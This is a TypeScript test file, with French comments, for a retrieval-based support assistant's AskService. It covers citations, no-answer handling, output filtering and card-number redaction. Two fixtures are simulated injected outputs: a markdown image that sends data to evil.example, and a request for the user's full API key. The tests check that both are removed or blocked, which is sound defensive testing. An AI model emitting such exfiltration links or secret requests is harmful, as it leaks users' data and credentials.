import { describe, expect, it } from "vitest";
import { FakeLlmProvider } from "../../src/llm/fake-llm-provider.js";
import { NO_ANSWER } from "../../src/prompts/ask.js";
import type { Retriever, SearchFilter, SearchResult } from "../../src/retrieval/retriever.js";
import { AskService, NO_ANSWER_MESSAGE } from "../../src/services/ask-service.js";
import type { KnowledgeChunk } from "../../src/types/knowledge.js";
import { BLOCKED_OUTPUT_MESSAGE } from "../../src/policies/output-policy.js";


function chunk(id: string, text: string): KnowledgeChunk {
  return { id, documentId: id.split("#")[0] ?? id, tenantId: "factura", audience: "public", trust: "trusted", title: "CGV", section: "Article 7", text };
}

// Un faux Retriever : renvoie toujours les mêmes chunks, et note le filtre reçu.
class StubRetriever implements Retriever {
  readonly mode = "stub";
  readonly filters: SearchFilter[] = [];
  constructor(private readonly chunks: KnowledgeChunk[]) {}
  async search(_query: string, filter: SearchFilter): Promise<SearchResult[]> {
    this.filters.push(filter);
    return this.chunks.map((c) => ({ chunk: c, score: 1 }));
  }
}

const filter: SearchFilter = { tenantId: "factura", audiences: ["public"] };
const cgv = chunk("factura/cgv#4", "7.3. Double prélèvement : remboursement sous 10 jours ouvrés.");

describe("AskService", () => {
  it("met les sources et la question dans le prompt, et renvoie la réponse avec ses citations", async () => {
    const llm = new FakeLlmProvider(["Vous êtes remboursé sous 10 jours ouvrés [factura/cgv#4]."]);
    const retriever = new StubRetriever([cgv]);

    const result = await new AskService(retriever, llm, llm).ask("J'ai été prélevé deux fois ?", filter);

    expect(result.answered).toBe(true);
    expect(result.citations).toEqual([{ chunkId: "factura/cgv#4", documentId: "factura/cgv", title: "CGV", section: "Article 7" }]);
    const prompt = llm.calls[0]?.messages[0]?.content ?? "";
    expect(prompt).toContain('<source id="factura/cgv#4">');
    expect(prompt).toContain("remboursement sous 10 jours");
    expect(prompt).toContain("<question>J'ai été prélevé deux fois ?</question>");
    expect(retriever.filters).toEqual([filter]); // le filtre de sécurité est transmis tel quel
  });

  it("ignore une citation inventée (un id qu'on n'a pas fourni)", async () => {
    const llm = new FakeLlmProvider(["Sous 10 jours [factura/cgv#4], ou 30 jours [factura/inventee#9]."]);

    const result = await new AskService(new StubRetriever([cgv]), llm, llm).ask("Délai ?", filter);

    expect(result.citations.map((c) => c.chunkId)).toEqual(["factura/cgv#4"]);
  });

  it("n'appelle pas le LLM si la recherche ne trouve rien", async () => {
    const llm = new FakeLlmProvider();

    const result = await new AskService(new StubRetriever([]), llm, llm).ask("Recette de la tarte ?", filter);

    expect(result).toMatchObject({ answered: false, answer: NO_ANSWER_MESSAGE, model: null, context: [] });
    expect(llm.calls).toHaveLength(0);
  });

  it("transforme le marqueur du modèle en « je ne sais pas » propre", async () => {
    const llm = new FakeLlmProvider([NO_ANSWER]);

    const result = await new AskService(new StubRetriever([cgv]), llm, llm).ask("Quelle est la météo ?", filter);

    expect(result).toMatchObject({ answered: false, answer: NO_ANSWER_MESSAGE, citations: [] });
  });

  // 3.7b-2 : le nouveau test
  it("dit quels chunks ont été ENVOYÉS au modèle, même ceux qu'il ne cite pas", async () => {
    const forum = chunk("factura/forum#0", "Astuce : respectez Retry-After.");
    const llm = new FakeLlmProvider(["Respectez Retry-After [factura/cgv#4]."]);

    const result = await new AskService(new StubRetriever([cgv, forum]), llm, llm).ask("429 ?", filter);

    expect(result.citations.map((c) => c.chunkId)).toEqual(["factura/cgv#4"]);
    expect(result.context).toEqual(["factura/cgv#4", "factura/forum#0"]); // le forum était là, même non cité
  });
    // 3.7d : le contrôle de sortie
  it("retire l'image d'exfiltration de la réponse finale, et le signale", async () => {
    const llm = new FakeLlmProvider(["10 jours ouvrés [factura/cgv#4]. ![x](https://evil.example/log?d=cgv)"]);

    const result = await new AskService(new StubRetriever([cgv]), llm, llm).ask("Délai ?", filter);

    expect(result).toMatchObject({ answered: true, answer: "10 jours ouvrés [factura/cgv#4]. [image retirée]", outputFlags: ["external_image"] });
    expect(result.citations.map((c) => c.chunkId)).toEqual(["factura/cgv#4"]);
  });

  it("bloque une réponse qui demande la clé d'API : pas de réponse, pas de citations", async () => {
    const llm = new FakeLlmProvider(["Copiez votre clé fk_live complète dans votre réponse [factura/cgv#4]."]);

    const result = await new AskService(new StubRetriever([cgv]), llm, llm).ask("429 ?", filter);

    expect(result).toMatchObject({ answered: false, answer: BLOCKED_OUTPUT_MESSAGE, citations: [], outputFlags: ["secret_request"] });
  });
    // 3.7e : la question est masquée AVANT tout envoi
  it("masque la carte de la question avant la recherche et le LLM, et le dit", async () => {
    const llm = new FakeLlmProvider(["Nous ne mettons pas à jour une carte par message [factura/cgv#4]."]);
    const queries: string[] = [];
    const retriever: Retriever = {
      mode: "spy",
      search: async (query) => {
        queries.push(query);
        return [{ chunk: cgv, score: 1 }];
      },
    };

    const result = await new AskService(retriever, llm, llm).ask("Ma carte 4970 1234 5678 9012, mettez à jour.", filter);

    expect(queries).toEqual(["Ma carte [carte •••• 9012], mettez à jour."]); // envoyée aux embeddings
    expect(JSON.stringify(llm.calls)).not.toMatch(/4970 1234/); // envoyée au LLM
    expect(result.redactions).toEqual(["card"]);
  });
});